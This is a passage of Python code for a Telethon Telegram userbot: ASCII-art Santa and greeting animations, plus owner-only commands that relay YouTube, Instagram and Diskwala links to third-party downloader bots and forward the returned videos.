"⠀⣾⣿⡟⠀⠀⠀⠀⠀⠀⠀⠀⢻⣿⣷⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠛⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠛⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀"
    )
    # Frame 3: Bag on ground
    s3 = (
"🎅⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⣠⣴⣶⣶⣶⣦⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⣼⣿⣿⣿⣿⣿⣿⣿⣷⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠈⢿⣿⠿⠛⠉⠉⠛⠿⣿⡿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⣿⣤⣀⣀⣀⣀⣤⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⢀⣿⣿⣿⡿⢿⣿⣿⣿⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⣾⣿⣿⡟⠀⠀⢻⣿⣿⣷⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⢰⣿⣿⡿⠀⠀⠀⠀⢿⣿⣿⡆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⣿⣿⣿⠁⠀⠀⠀⠀⠈⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⢠⣿⣿⠇⠀⠀⠀⠀⠀⠀⠸⣿⣿⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⣾⣿⡟⠀⠀⠀⠀⠀⠀⠀⠀⢻⣿⣷⠀⠀⠀🎁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠛⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠛⠀⣠⣾⣷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀"
    )
    # Frame 4: Taking out gift
    s4 = (
"🎅⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⣠⣴⣶⣶⣶⣦⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⣼⣿⣿⣿⣿⣿⣿⣿⣷⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠈⢿⣿⠿⠛⠉⠉⠛⠿⣿⡿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⣿⣤⣀⣀⣀⣀⣤⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀🎁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⢀⣿⣿⣿⡿⢿⣿⣿⣿⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⣾⣿⣿⡟⠀⠀⢻⣿⣿⣷⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⢰⣿⣿⡿⠀⠀⠀⠀⢿⣿⣿⡆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⣿⣿⣿⠁⠀⠀⠀⠀⠈⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⢠⣿⣿⠇⠀⠀⠀⠀⠀⠀⠸⣿⣿⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⣾⣿⡟⠀⠀⠀⠀⠀⠀⠀⠀⢻⣿⣷⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠛⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠛⠀⣠⣾⣷⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀"
    )
    # Frame 5: Merry Christmas!
    s5 = (
"🎅🎄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⣠⣴⣶⣶⣶⣦⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⣼⣿⣿⣿⣿⣿⣿⣿⣷⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠈⢿⣿⠿⠛⠉⠉⠛⠿⣿⡿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⣿⣤⣀⣀⣀⣀⣤⣿⠀⠀⠀⠀⠀🎁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⢀⣿⣿⣿⡿⢿⣿⣿⣿⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⠀⣾⣿⣿⡟⠀⠀⢻⣿⣿⣷⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⢰⣿⣿⡿⠀⠀⠀⠀⢿⣿⣿⡆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠀⣿⣿⣿⠁⠀⠀⠀⠀⠈⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⢠⣿⣿⠇⠀⠀⠀⠀⠀⠀⠸⣿⣿⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⣾⣿⡟⠀⠀⠀⠀⠀⠀⠀⠀⢻⣿⣷⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\n"
"⠀⠛⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠛⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀"
    )
    return {"title":"🎅🎄", "frames":[s1, s2, s3, s4, s5], "is_santa": True}

ART_VARIANTS = [_variant_classic, _variant_rose, _variant_teddy, _variant_panda, _variant_balloon, _variant_star, _variant_sunflower, _variant_tulip, _variant_cherry, _variant_lotus, _variant_daisy]

# ====== Dedicated Santa Animation ("hi santa") ======
@client.on(events.NewMessage(pattern=r'(?i)^\s*hi\s+santa\s*$', outgoing=True))
async def animated_hi_santa(event: events.NewMessage.Event):
    if not await is_owner(event):
        return
    target_name = "there"
    if event.is_reply:
        try:
            rm = await event.get_reply_message()
            sender = await rm.get_sender()
            target_name = _display_name(sender)
        except Exception:
            target_name = "there"
    elif event.is_private:
        try:
            peer = await event.get_chat()
            target_name = _display_name(peer)
        except Exception:
            pass
    else:
        try:
            chat = await event.get_chat()
            target_name = getattr(chat, "title", "everyone")
        except Exception:
            target_name = "everyone"

    # Always show Santa animation
    variant = _variant_santa()
    frames = variant["frames"]
    
    try:
        # Frame 1: Santa appears with bag on shoulder
        msg = await event.respond(f"<pre>{frames[0]}</pre>", parse_mode='html')
        await asyncio.sleep(1.0)
        
        # Frame 2: Santa lowering bag
        await safe_edit(msg, f"<pre>{frames[1]}</pre>", parse_mode='html')
        await asyncio.sleep(1.0)
        
        # Frame 3: Bag on ground
        await safe_edit(msg, f"<pre>{frames[2]}</pre>", parse_mode='html')
        await asyncio.sleep(1.0)
        
        # Frame 4: Taking out gift
        await safe_edit(msg, f"<pre>{frames[3]}</pre>", parse_mode='html')
        await asyncio.sleep(1.2)
        
        # Frame 5: Final with Merry Christmas
        await safe_edit(msg, f"<pre>{frames[4]}</pre>", parse_mode='html')
        await asyncio.sleep(0.8)
        
        # Big Merry Christmas message
        xmas_msg = (
            "🎄🎅🎄🎅🎄🎅🎄🎅🎄🎅🎄🎅🎄\n\n"
            "███╗   ███╗███████╗██████╗ ██████╗ ██╗   ██╗\n"
            "████╗ ████║██╔════╝██╔══██╗██╔══██╗╚██╗ ██╔╝\n"
            "██╔████╔██║█████╗  ██████╔╝██████╔╝ ╚████╔╝ \n"
            "██║╚██╔╝██║██╔══╝  ██╔══██╗██╔══██╗  ╚██╔╝  \n"
            "██║ ╚═╝ ██║███████╗██║  ██║██║  ██║   ██║   \n"
            "╚═╝     ╚═╝╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   \n\n"
            " ██████╗██╗  ██╗██████╗ ██╗███████╗████████╗███╗   ███╗ █████╗ ███████╗\n"
            "██╔════╝██║  ██║██╔══██╗██║██╔════╝╚══██╔══╝████╗ ████║██╔══██╗██╔════╝\n"
            "██║     ███████║██████╔╝██║███████╗   ██║   ██╔████╔██║███████║███████╗\n"
            "██║     ██╔══██║██╔══██╗██║╚════██║   ██║   ██║╚██╔╝██║██╔══██║╚════██║\n"
            "╚██████╗██║  ██║██║  ██║██║███████║   ██║   ██║ ╚═╝ ██║██║  ██║███████║\n"
            " ╚═════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝╚══════╝   ╚═╝   ╚═╝     ╚═╝╚═╝  ╚═╝╚══════╝\n\n"
            f"🎁 Hello, {target_name}! 🎁\n\n"
            "🌟 May your holidays be filled with joy! 🌟\n"
            "❄️ Wishing you a magical Christmas season! ❄️\n\n"
            "🎅🎄🎅🎄🎅🎄🎅🎄🎅🎄🎅🎄🎅"
        )
        await safe_edit(msg, f"<pre>{xmas_msg}</pre>", parse_mode='html')
    except Exception:
        pass

@client.on(events.NewMessage(pattern=r'(?i)^\s*hi\s*$', outgoing=True))
async def animated_hi(event: events.NewMessage.Event):
    if not await is_owner(event):
        return
    target_name = "there"
    if event.is_reply:
        try:
            rm = await event.get_reply_message()
            sender = await rm.get_sender()
            target_name = _display_name(sender)
        except Exception:
            target_name = "there"
    elif event.is_private:
        try:
            peer = await event.get_chat()
            target_name = _display_name(peer)
        except Exception:
            pass
    else:
        try:
            chat = await event.get_chat()
            target_name = getattr(chat, "title", "everyone")
        except Exception:
            target_name = "everyone"

    # Random animation from non-Santa variants
    variant = random.choice(ART_VARIANTS)()
    title = variant["title"]
    f1, f2 = variant["frames"]
    
    try:
        msg = await event.respond(f"<pre>{f1}\n\n⠋ Hello, {target_name}! {title}</pre>", parse_mode='html')
        for i in range(1, 14):
            spin = SPINNER[i % len(SPINNER)]
            frame = f1 if i % 2 == 0 else f2
            txt = f"<pre>{frame}\n\n{spin} Hello, {target_name}! {title}</pre>"
            await safe_edit(msg, txt, parse_mode='html')
            await asyncio.sleep(0.35)
    except Exception:
        pass

# ====== YouTube download command (/yt) - owner and approved users ======
@client.on(events.NewMessage(pattern=r'^/yt\s+(.+)$', outgoing=True))
async def handle_youtube_command(event):
    if not await is_owner(event):
        return

    youtube_link = event.pattern_match.group(1).strip()

    # Delete command immediately
    await event.delete()

    # Check if this was a reply to someone
    if event.is_reply:
        try:
            # Get the original message we replied to
            reply_msg = await event.get_reply_message()
            # Start download process as reply to the original message
            await relay_ytdl_360p(reply_msg, youtube_link)
        except Exception as e:
            # Fallback: send normally
            await client.send_message(event.chat_id, f"❗ Error: {e}")
    else:
        # Start download in the same chat
        try:
            await relay_ytdl_360p(event, youtube_link)
        except Exception as e:
            await client.send_message(event.chat_id, f"❗ Error: {e}")

# ====== Instagram download command (/ig) - owner and approved users ======
@client.on(events.NewMessage(pattern=r'^/ig\s+(.+)$', outgoing=True))
async def handle_instagram_command(event):
    if not await is_owner(event):
        return

    instagram_link = event.pattern_match.group(1).strip()

    # Delete command immediately
    await event.delete()

    # Check if this was a reply to someone
    if event.is_reply:
        try:
            # Get the original message we replied to
            reply_msg = await event.get_reply_message()
            # Start download process as reply to the original message
            await relay_instagram_download(reply_msg, instagram_link)
        except Exception as e:
            # Fallback: send normally
            await client.send_message(event.chat_id, f"❗ Error: {e}")
    else:
        # Start download in the same chat
        try:
            await relay_instagram_download(event, instagram_link)
        except Exception as e:
            await client.send_message(event.chat_id, f"❗ Error: {e}")


# ====== YouTube download command (/yt1) for owner with Anything Downloder bot ======
@client.on(events.NewMessage(pattern=r'^/yt1\s+(.+)$', outgoing=True))
async def handle_youtube_anything_command(event):
    if not await is_owner(event):
        return

    youtube_link = event.pattern_match.group(1).strip()

    # Delete command immediately
    await event.delete()

    # Check if this was a reply to someone
    if event.is_reply:
        try:
            # Get the original message we replied to
            reply_msg = await event.get_reply_message()
            # Start download process as reply to the original message
            await relay_ytdl_anything_bot(reply_msg, youtube_link)
        except Exception as e:
            # Fallback: send normally
            await client.send_message(event.chat_id, f"❗ Error: {e}")
    else:
        # Start download in the same chat
        try:
            await relay_ytdl_anything_bot(event, youtube_link)
        except Exception as e:
            await client.send_message(event.chat_id, f"❗ Error: {e}")

# ====== NEW: Diskwala download command (/disk) - Parallel requests supported ======
@client.on(events.NewMessage(pattern=r'^/disk\s+(.+)$', outgoing=True))
async def handle_disk_command(event):
    """Handle /disk command with parallel request support"""
    if not await is_owner(event):
        return

    disk_link = event.pattern_match.group(1).strip()

    # Delete command immediately
    await event.delete()

    # Start background task - this allows multiple parallel requests
    if event.is_reply:
        try:
            reply_msg = await event.get_reply_message()
            # Fire and forget - don't await, spawn background task
            asyncio.create_task(relay_disk_download(reply_msg, disk_link))
        except Exception as e:
            await client.send_message(event.chat_id, f"❗ Error: {e}")
    else:
        try:
            # Fire and forget - don't await, spawn background task
            asyncio.create_task(relay_disk_download(event, disk_link))
        except Exception as e:
            await client.send_message(event.chat_id, f"❗ Error: {e}")

# ====== Diskwala download relay function ======
async def relay_disk_download(user_event, disk_url: str):
    """Download video from diskwala via @Doubtbustbot - runs in background"""
    DOUBTBUST_BOT = "Doubtbustbot"
    
    # Each request gets its own conversation - enables parallel downloads
    async with client.conversation(DOUBTBUST_BOT, timeout=180) as conv:
        anchor = await user_event.reply("⏬ Preparing diskwala download…")
        stop_event = asyncio.Event()
        anim_task = asyncio.create_task(run_colorful_download_animation(
            anchor, stop_event, title="Downloading diskwala video"
        ))
        
        try:
            # Send diskwala URL to bot
            await conv.send_message(disk_url)
            
            # Wait for video response (up to 3 minutes)
            media_msg = None
            end_deadline = time.time() + 180  # 3 minutes timeout
            
            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=15)
                    
                    # Check if this is a video file
                    if getattr(m, "media", None):
                        media = m.media
                        is_video = False
                        
                        if hasattr(media, "document"):
                            doc = media.document
                            if hasattr(doc, "mime_type") and "video" in doc.mime_type:
                                is_video = True
                        elif hasattr(media, "video"):
                            is_video = True
                        
                        if is_video:
                            media_msg = m
                            break
                
                except asyncio.TimeoutError:
                    continue
            
            if not media_msg:
                await safe_edit(anchor, "🟥 Bot didn't send video within 3 minutes.")
                stop_event.set()
                return
            
            stop_event.set()
            await asyncio.sleep(0)
            
            # Delete the processing message
            try:
                await anchor.delete()
            except Exception:
                pass
            
            # Send ONLY the clean video (no text) to owner
            await user_event.reply(file=media_msg.media)
            
            # Archive the bot chat
            try:
                bot_entity = await client.get_entity(DOUBTBUST_BOT)
                await client.edit_folder(bot_entity, folder=1)
            except Exception as e:
                print(f"Could not archive Doubtbustbot: {e}")
        
        except Exception as e:
            with contextlib.suppress(Exception):
                await safe_edit(anchor, f"❌ Download failed: {e}")
            stop_event.set()
        finally:
            with contextlib.suppress(Exception):
                await anim_task

# ====== YouTube Anything Downloder bot: Simple video wait ======
async def relay_ytdl_anything_bot(user_event, yt_url: str):
    ANYTHING_BOT = "Anything_Downloder_bot"
    
    async with client.conversation(ANYTHING_BOT, timeout=180) as conv:
        anchor = await user_event.reply("⏬ Preparing download…")
        stop_event = asyncio.Event()
        anim_task = asyncio.create_task(run_colorful_download_animation(anchor, stop_event, title="Downloading video"))
        
        try:
            # Send YouTube URL to bot
            await conv.send_message(yt_url)
            
            # Bot will respond with: "⏳ Downloading your media... Wait 10 seconds ... 🎶"
            # Wait for this confirmation message first
            try:
                confirmation_msg = await conv.get_response(timeout=10)
                print(f"Bot response: {confirmation_msg.raw_text if hasattr(confirmation_msg, 'raw_text') else 'No text'}")
            except asyncio.TimeoutError:
                print("No confirmation message from bot, proceeding to wait for video...")
            
            # Now wait maximum 2 minutes for video response
            media_msg = None
            end_deadline = time.time() + 120  # 2 minutes timeout
            
            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=15)
                    
                    # Check if this is a video file
                    if getattr(m, "media", None):
                        media = m.media
                        is_video = False
                        
                        if hasattr(media, "document"):
                            doc = media.document
                            if hasattr(doc, "mime_type") and "video" in doc.mime_type:
                                is_video = True
                        elif hasattr(media, "video"):
                            is_video = True
                        
                        if is_video:
                            media_msg = m
                            break
                
                except asyncio.TimeoutError:
                    continue
            
            if not media_msg:
                await safe_edit(anchor, "🟥 Bot didn't send video file within 2 minutes.")
                stop_event.set()
                return
            
            stop_event.set()
            await asyncio.sleep(0)
            await safe_edit(anchor, f"{GREEN} Video downloaded!\n{'█'*20}\n{CHECK} Sending file…")
            
            # Send the video to owner
            sent = await user_event.reply(file=media_msg.media)
            
            # Archive the bot chat
            try:
                bot_entity = await client.get_entity(ANYTHING_BOT)
                await client.edit_folder(bot_entity, folder=1)
            except Exception as e:
                print(f"Could not archive Anything Downloder bot: {e}")
        
        except Exception as e:
            with contextlib.suppress(Exception):
                await safe_edit(anchor, f"❌ Download failed: {e}")
            stop_event.set()
        finally:
            with contextlib.suppress(Exception):
                await anim_task

# ====== YouTube Gozilla bot: FIXED auto 420p with adaptive detection ======
async def relay_ytdl_480p_gozilla(user_event, yt_url: str):
    GOZILLA_BOT = "Gozillabot_Downloaderbot"
    
    async with client.conversation(GOZILLA_BOT, timeout=300) as conv:
        anchor = await user_event.reply("⏬ Preparing download…")
        stop_event = asyncio.Event()
        anim_task = asyncio.create_task(run_colorful_download_animation(anchor, stop_event, title="Downloading your video"))
        
        try:
            # Send YouTube URL to bot
            await conv.send_message(yt_url)
            
            # Strategy 1: PRIORITY - Check if video is sent immediately (within 3 seconds)
            immediate_video = None
            start_time = time.time()
            button_click_timestamp = time.time()
            
            # Check multiple times within 3 seconds for immediate video
            check_attempts = 0
            while time.time() - start_time < 3 and check_attempts < 6:
                try:
                    quick_response = await conv.get_response(timeout=0.5)
                    
                    # Check if this is a video file
                    if getattr(quick_response, "media", None):
                        media = quick_response.media
                        is_video = False
                        
                        if hasattr(media, "document"):
                            doc = media.document
                            if hasattr(doc, "mime_type") and "video" in doc.mime_type:
                                is_video = True
                        elif hasattr(media, "video"):
                            is_video = True
                        
                        if is_video:
                            immediate_video = quick_response
                            break
                
                except asyncio.TimeoutError:
                    check_attempts += 1
                    await asyncio.sleep(0.5)
                    continue
            
            # If video sent immediately within 3 seconds, send it directly
            if immediate_video:
                stop_event.set()
                await asyncio.sleep(0)
                await safe_edit(anchor, f"{GREEN} Video downloaded (direct)!\n{'█'*20}\n{CHECK} Sending file…")
                
                # Send the video
                sent = await user_event.reply(file=immediate_video.media)
                
                # Archive the bot
                try:
                    gozilla_entity = await client.get_entity(GOZILLA_BOT)
                    await client.edit_folder(gozilla_entity, folder=1)
                except Exception as e:
                    print(f"Could not archive Gozilla bot: {e}")
                
                return
            
            # Strategy 2: Look for quality buttons (if no immediate video)
            quality_msg = None
            attempts = 0
            max_attempts = 10

            while attempts < max_attempts:
                try:
                    response = await conv.get_response(timeout=15)

                    # First check if this is a video (bot might send video after delay)
                    if getattr(response, "media", None):
                        media = response.media
                        is_video = False
                        
                        if hasattr(media, "document"):
                            doc = media.document
                            if hasattr(doc, "mime_type") and "video" in doc.mime_type:
                                is_video = True
                        elif hasattr(media, "video"):
                            is_video = True
                        
                        if is_video:
                            # Video arrived! Send it immediately
                            stop_event.set()
                            await asyncio.sleep(0)
                            await safe_edit(anchor, f"{GREEN} Video downloaded!\n{'█'*20}\n{CHECK} Sending file…")
                            
                            sent = await user_event.reply(file=response.media)
                            
                            try:
                                gozilla_entity = await client.get_entity(GOZILLA_BOT)
                                await client.edit_folder(gozilla_entity, folder=1)
                            except Exception as e:
                                print(f"Could not archive Gozilla bot: {e}")
                            
                            return

                    # Check if this message has quality buttons
                    if getattr(response, "buttons", None):
                        has_quality = False

                        for row in response.buttons:
                            for btn in row:
                                btn_text = getattr(btn, "text", "").lower()
                                if any(quality in btn_text for quality in ["420", "480", "360", "720", "mp4", "quality"]):
                                    has_quality = True
                                    break
                            if has_quality:
                                break

                        if has_quality:
                            quality_msg = response
                            break

                    attempts += 1
                    await asyncio.sleep(1)

                except asyncio.TimeoutError:
                    attempts += 1
                    continue

            if not quality_msg:
                await safe_edit(anchor, "❌ Service temporarily unavailable. Please try again.")
                stop_event.set()
                return

            # Click 420p button (prioritizes 420p)
            clicked = False

            try:
                wanted_texts = ["420p", "420 p", "mp4 420p", "420"]
                buttons = quality_msg.buttons

                for want in wanted_texts:
                    for row_idx, row in enumerate(buttons):
                        for col_idx, btn in enumerate(row):
                            btn_text = getattr(btn, "text", "").lower()
                            if want in btn_text:
                                await quality_msg.click(row_idx, col_idx)
                                clicked = True
                                button_click_timestamp = time.time()
                                break
                        if clicked:
                            break
                    if clicked:
                        break

                if not clicked:
                    # Fallback: click first button
                    await quality_msg.click(0, 0)
                    button_click_timestamp = time.time()

            except Exception as e:
                await safe_edit(anchor, f"❌ Failed to click quality button: {e}")
                stop_event.set()
                return

            await asyncio.sleep(2)

            # Now wait for the actual video file (Only accept videos sent AFTER button click)
            media_msg = None
            end_deadline = time.time() + 180  # 3 minutes timeout

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=20)

                    # Only consider messages sent AFTER button click
                    if hasattr(m, 'date') and m.date.timestamp() > button_click_timestamp:
                        if getattr(m, "media", None):
                            media = m.media

                            if hasattr(media, "document"):
                                doc = media.document
                                if hasattr(doc, "mime_type") and "video" in doc.mime_type:
                                    media_msg = m
                                    break
                            elif hasattr(media, "video"):
                                media_msg = m
                                break

                except asyncio.TimeoutError:
                    continue

            if not media_msg:
                await safe_edit(anchor, "🟥 Bot didn't send video file in time.")
                stop_event.set()
                return

            stop_event.set()
            await asyncio.sleep(0)
            await safe_edit(anchor, f"{GREEN} Video downloaded!\n{'█'*20}\n{CHECK} Sending file…")

            # Send the video
            sent = await user_event.reply(file=media_msg.media)

            # Archive the Gozilla bot chat
            try:
                gozilla_entity = await client.get_entity(GOZILLA_BOT)
                await client.edit_folder(gozilla_entity, folder=1)
            except Exception as e:
                print(f"Could not archive Gozilla bot: {e}")

        except Exception as e:
            with contextlib.suppress(Exception):
                await safe_edit(anchor, f"❌ Download failed: {e}")
            stop_event.set()
        finally:
            with contextlib.suppress(Exception):
                await anim_task

# ====== YouTube: auto 360p with colorful animation ======
async def _click_button_by_text(msg, wanted_texts: List[str]) -> bool:
    try:
        buttons = getattr(msg, "buttons", None)
        if not buttons:
            return False
        flat = []
        for r, row in enumerate(buttons):
            for c, b in enumerate(row):
                t = (getattr(b, "text", "") or "").strip()
                flat.append((t, r, c))
        for w in wanted_texts:
            for t, r, c in flat:
                if w in t.lower():
                    try:
                        await msg.click(text=t)
                        return True
                    except Exception:
                        try:
                            await msg.click(r, c)
                            return True
                        except Exception:
                            pass
        # fallback: first button
        t, r, c = flat[0]
        try:
            await msg.click(r, c)
            return True
        except Exception:
            return False
    except Exception:
        return False

async def relay_instagram_download(user_event, ig_url: str):
    async with client.conversation(INSTAGRAM_BOT, timeout=300) as conv:
        anchor = await user_event.reply("📸 Preparing Instagram download…")
        stop_event = asyncio.Event()
        anim_task = asyncio.create_task(run_colorful_download_animation(anchor, stop_event, title="Downloading Instagram"))

        try:
            # Send Instagram URL to bot
            await conv.send_message(ig_url)

            # Wait for the video file
            media_msg = None
            end_deadline = time.time() + 180  # 3 minutes timeout

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=20)

                    # Check if this is a video file
                    if getattr(m, "media", None):
                        media = m.media

                        # Check if it's a video document
                        if hasattr(media, "document"):
                            doc = media.document
                            if hasattr(doc, "mime_type") and "video" in doc.mime_type:
                                media_msg = m
                                break
                        # Or if it's a video message
                        elif hasattr(media, "video"):
                            media_msg = m
                            break

                except asyncio.TimeoutError:
                    continue

            if not media_msg:
                await safe_edit(anchor, "🟥 Bot didn't send video file in time.")
                stop_event.set()
                return

            stop_event.set()
            await asyncio.sleep(0)
            await safe_edit(anchor, f"{GREEN} Instagram video downloaded!\n{'█'*20}\n{CHECK} Sending file…")

            # Send only the video file to user (no text/caption)
            sent = await user_event.reply(file=media_msg.media)

            # Add success message
            await sent.reply("✅ Instagram video successfully downloaded!")

        except Exception as e:
            with contextlib.suppress(Exception):
                await safe_edit(anchor, f"🟥 Download failed: {e}")
            stop_event.set()
        finally:
            with contextlib.suppress(Exception):
                await anim_task

async def relay_ytdl_360p(user_event, yt_url: str):
    async with client.conversation(YTDL_BOT, timeout=300) as conv:
        anchor = await user_event.reply("⏬ Preparing download…")
        stop_event = asyncio.Event()
        anim_task = asyncio.create_task(run_colorful_download_animation(anchor, stop_event, title="Downloading video"))
        try:
            # Send YouTube URL to bot
            await conv.send_message(yt_url)
            print(f"[YT] Sent link to bot: {yt_url}")

            # Collect all responses and find quality message
            quality_msg = None
            all_messages = []
            start_time = time.time()
            
            # Wait up to 45 seconds to get quality options
            while time.time() - start_time < 45:
                try:
                    msg = await conv.get_response(timeout=10)
                    all_messages.append(msg)
                    
                    # Debug: Print message info
                    has_buttons = getattr(msg, "buttons", None) is not None
                    msg_text = getattr(msg, "text", "") or ""
                    print(f"[YT] Got message - Has buttons: {has_buttons}, Text preview: {msg_text[:50] if msg_text else 'No text'}")
                    
                    # Check if this message has quality buttons
                    if has_buttons:
                        buttons = msg.buttons
                        button_texts = []
                        
